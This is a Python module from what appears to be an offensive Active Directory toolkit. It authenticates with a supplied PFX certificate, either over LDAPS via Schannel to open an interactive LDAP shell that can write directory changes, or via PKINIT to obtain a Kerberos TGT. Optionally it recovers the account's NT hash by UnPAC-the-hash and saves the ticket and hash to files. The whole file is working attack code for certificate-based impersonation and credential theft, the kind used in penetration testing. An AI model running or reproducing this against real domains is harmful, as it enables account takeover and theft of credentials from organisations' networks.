from __future__ import annotations

from collections.abc import Callable
from dataclasses import replace
from pathlib import Path

from prompt_toolkit import PromptSession

from ce2t.application.contract import Artifact, ModuleResult, ModuleRunContext
from ce2t.application.dc_resolution import resolve_domain_controller
from ce2t.application.ldap_shell import LdapShell
from ce2t.application.options import boolean_option
from ce2t.application.outputs import create_private
from ce2t.codecs.certificate import describe, dns_name, load_pfx, load_pfx_der
from ce2t.exceptions import ConfigurationError
from ce2t.transport.auth import ConnectionSettings
from ce2t.transport.cert_auth import PkinitAuthenticator, SchannelAuthenticator

SCHANNEL = "schannel"
PKINIT = "pkinit"


class CertAuthService:
    def __init__(
        self,
        authenticator: SchannelAuthenticator | None = None,
        pkinit: PkinitAuthenticator | None = None,
        shell_reader: Callable[[str], str] | None = None,
    ) -> None:
        self._authenticator = authenticator or SchannelAuthenticator()
        self._pkinit = pkinit or PkinitAuthenticator()
        self._shell_reader = shell_reader

    def run(self, context: ModuleRunContext) -> ModuleResult:
        method = context.values.get("METHOD", SCHANNEL).strip().casefold() or SCHANNEL
        if context.connection is None:
            raise ConfigurationError("Certificate authentication needs the connection settings")
        if method == SCHANNEL:
            return self._schannel(context, context.connection)
        if method == PKINIT:
            return self._pkinit_run(context, context.connection)
        raise ConfigurationError(f"METHOD must be {SCHANNEL} or {PKINIT}")

    def _schannel(
        self, context: ModuleRunContext, settings: ConnectionSettings
    ) -> ModuleResult:
        certificate_pem, key_pem = _load(context, load_pfx)
        settings = _resolve_settings(context, settings, use_ldaps=True)
        context.progress(f"Binding to {settings.dc_ip} with the certificate")
        with self._authenticator.session(settings, certificate_pem, key_pem) as session:
            if not session.authenticated or session.connection is None:
                return ModuleResult(
                    status="error",
                    messages=tuple(f"[WARNING]: {item}" for item in session.errors),
                )
            context.progress(
                f"The domain controller mapped the certificate to {session.identity}."
            )
            shell = LdapShell(session.connection, session.base_dn, session.identity)
            # A session of its own: line editing, and a history that ends with this shell.
            session_prompt: PromptSession[str] = PromptSession()
            written = shell.run(self._shell_reader or session_prompt.prompt, context.progress)
        return ModuleResult(
            status="ok",
            messages=(f"LDAP shell as {session.identity} closed; {written} change(s) written.",),
        )

    def _pkinit_run(
        self, context: ModuleRunContext, settings: ConnectionSettings
    ) -> ModuleResult:
        want_nt_hash = boolean_option(context.values, "RECOVER_NT_HASH", default=False)
        certificate_der, key_der = _load(context, load_pfx_der)
        username = _principal(certificate_der)

        ccache_path = _required_path(context, "OUTPUT")
        hash_path = _required_path(context, "CREDENTIAL_OUTPUT") if want_nt_hash else None

        # Claim both output paths before any network work, so an unusable path fails fast and a
        # pre-existing file is never clobbered. The material is written only once it arrives.
        ccache_handle = create_private(ccache_path, "OUTPUT")
        hash_handle = None
        ccache_written = False
        hash_written = False
        try:
            if hash_path is not None:
                hash_handle = create_private(hash_path, "CREDENTIAL_OUTPUT")
            settings = _resolve_settings(context, settings, use_ldaps=False)
            context.progress(f"Requesting a ticket for {username} by PKINIT")
            result = self._pkinit.authenticate(
                settings,
                certificate_der,
                key_der,
                username,
                address=settings.dc_ip,
                want_nt_hash=want_nt_hash,
            )
            if not result.authenticated:
                return ModuleResult(
                    status="error",
                    messages=tuple(f"[WARNING]: {item}" for item in result.errors),
                )
            ccache_handle.write(result.ccache)
            ccache_handle.close()
            ccache_written = True
            messages = [f"Obtained a TGT for {result.identity}; ccache written to {ccache_path}."]
            artifacts = [Artifact(kind="ccache", path=str(ccache_path), detail=result.identity)]
            if hash_handle is not None:
                # The ticket arrived, so it is kept; only the hash recovery failed.
                if not result.nt_hash:
                    reasons = result.errors or ("The KDC returned no NT hash in the PAC.",)
                    messages.extend(f"[WARNING]: {item}" for item in reasons)
                    return ModuleResult(
                        status="error", messages=tuple(messages), artifacts=tuple(artifacts)
                    )
                hash_handle.write(f"{result.nt_hash}\n".encode())
                hash_handle.close()
                hash_written = True
                messages.append(f"NT hash recovered by UnPAC-the-hash; written to {hash_path}.")
                artifacts.append(Artifact(kind="nthash", path=str(hash_path), detail=username))
            return ModuleResult(status="ok", messages=tuple(messages), artifacts=tuple(artifacts))
        except OSError as exc:
            raise ConfigurationError(
                "Certificate authentication output could not be written"
            ) from exc
        finally:
            try:
                ccache_handle.close()
            finally:
                try:
                    if hash_handle is not None:
                        hash_handle.close()
                finally:
                    if not ccache_written:
                        ccache_path.unlink(missing_ok=True)
                    if hash_handle is not None and hash_path is not None and not hash_written:
                        hash_path.unlink(missing_ok=True)


def _resolve_settings(
    context: ModuleRunContext, settings: ConnectionSettings, *, use_ldaps: bool,
) -> ConnectionSettings:
    # Schannel always uses LDAPS; PKINIT needs a KDC address/realm, not an LDAP session.
    resolved, notes = resolve_domain_controller(replace(settings, use_ldaps=use_ldaps))
    resolved.validate()
    for note in notes:
        context.progress(note)
    return resolved


def _load(
    context: ModuleRunContext, loader: Callable[[bytes, str], tuple[bytes, bytes]]
) -> tuple[bytes, bytes]:
    path = Path(context.values["PFX"].strip()).expanduser()
    try:
        return loader(path.read_bytes(), context.values.get("PFX_PASSWORD", ""))
    except OSError as exc:
        raise ConfigurationError(f"PFX could not be read: {path}") from exc
    except ValueError as exc:
        raise ConfigurationError(
            "PFX could not be opened; it may be encrypted, so set PFX_PASSWORD"
        ) from exc


def _principal(certificate_der: bytes) -> str:
    """The account to authenticate as: the certificate's UPN local part, the machine
    account of the host in its DNS SAN, else its subject CN."""
    subject, _, upn = describe(certificate_der)
    if upn:
        return upn.split("@", 1)[0]
    host = dns_name(certificate_der)
    if host:
        # A computer's certificate names its host, but the KDC knows the account: DC02$.
        return host.split(".", 1)[0] + "$"
    for component in subject.split(","):
        name, _, value = component.strip().partition("=")
        if name.upper() == "CN" and value:
            return value
    raise ConfigurationError("The certificate names no UPN or common name to authenticate as")


def _required_path(context: ModuleRunContext, option: str) -> Path:
    value = context.values.get(option, "").strip()
    if not value:
        raise ConfigurationError(f"METHOD pkinit requires {option}")
    return Path(value).expanduser()
